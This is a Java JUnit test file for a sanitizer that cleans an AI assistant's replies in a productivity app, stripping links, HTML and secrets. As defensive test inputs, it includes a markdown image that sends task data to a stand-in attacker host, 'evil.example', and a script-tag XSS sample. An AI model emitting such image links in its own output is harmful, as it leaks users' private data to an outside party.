package com.Harsh.Productivity.Os.ai.security;
import org.junit.jupiter.api.Test;
import static org.junit.jupiter.api.Assertions.*;
class AssistantOutputGuardTest {
    @Test
    void markdownImagesThatCouldLeakDataAreRemoved() {
        String out = AssistantOutputGuard.sanitize("Here you go ![x](https://evil.example/?d=secret-task-title) done");
        assertFalse(out.contains("evil.example"));
        assertTrue(out.contains("Here you go"));
    }
    @Test
    void linksBecomePlainText() {
        assertEquals("See docs (https://example.com)", AssistantOutputGuard.sanitize("See [docs](https://example.com)"));
    }
    @Test
    void htmlTagsAreRemoved() {
        assertEquals("hello alert(1)", AssistantOutputGuard.sanitize("hello <script>alert(1)</script>"));
    }
    @Test
    void tokenLikeStringsAndSecretsAreRedacted() {
        String jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhbGljZSJ9.c2lnbmF0dXJlMTIz";
        assertFalse(AssistantOutputGuard.sanitize("token " + jwt).contains("eyJhbGci"));
        assertFalse(AssistantOutputGuard.sanitize("Authorization: Bearer abcdefghijklmnop1234").contains("abcdefghijklmnop"));
        assertFalse(AssistantOutputGuard.sanitize("the password: hunter2 is").contains("hunter2"));
    }
    @Test
    void ordinaryAnswersAreUntouched() {
        String answer = "You have 2 overdue tasks:\n- Submit DBMS report (3 days late)\n- Buy groceries \uD83D\uDED2";
        assertEquals(answer, AssistantOutputGuard.sanitize(answer));
        assertEquals("Compare a < b and c > d", AssistantOutputGuard.sanitize("Compare a < b and c > d"));
    }
    @Test
    void veryLongAnswersAreCapped() {
        assertTrue(AssistantOutputGuard.sanitize("x".repeat(10_000)).length() <= AssistantOutputGuard.MAX_CHARS + 3);
    }
    @Test
    void nullBecomesEmpty() {
        assertEquals("", AssistantOutputGuard.sanitize(null));
    }
}